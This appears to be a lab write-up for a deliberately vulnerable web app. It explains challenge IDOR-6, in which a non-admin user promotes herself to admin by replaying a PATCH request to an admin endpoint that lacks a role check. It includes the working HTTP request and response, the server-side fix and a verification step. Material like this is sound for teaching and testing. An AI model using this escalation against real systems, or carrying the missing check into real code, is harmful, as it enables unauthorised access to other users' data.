# IDOR-6 · Promote yourself to admin

| | |
|---|---|
| Type | Vertical (privilege escalation), write |
| Endpoint | `PATCH /api/admin/users/:id` |
| Code | `backend/src/routes/admin.ts`, middleware `adminOrVuln` marked `IDOR-6` |
| Impact | Any user becomes an admin and gets the whole admin panel: user list with emails, bans, subscription cancellations, lab reset |

## How to find it
1. Switch **Viewing as** to `admin` and change a user's role in **Admin → Users** with a proxy running. The request is `PATCH /api/admin/users/<id>` with `{"role":"creator"}`.
2. Switch back to `eve`. The Admin link is hidden and `/admin` says "Admins only", because every other admin endpoint is protected.
3. Replay the captured request with eve's cookie and her own ID, `6`.

## Proof
```http
PATCH /api/admin/users/6 HTTP/1.1
Cookie: sb_session=<eve's sb_session cookie, or none: eve is the default>
Content-Type: application/json

{"role":"admin"}

HTTP/1.1 200 OK
{"id":6,"username":"eve","role":"admin","bannedAt":null}
```
Reload the app: the Admin panel link appears for eve. The audit log shows `eve set role admin user:6`, a non-admin performing an admin action.

## Fix
Apply the role check on the server for every admin route, ideally once at the router level so a new route can't forget it:
```ts
admin.use(requireAdmin);   // before any route is declared
```

## Verify
In secure mode the request returns `403 {"error":"Admins only"}`.
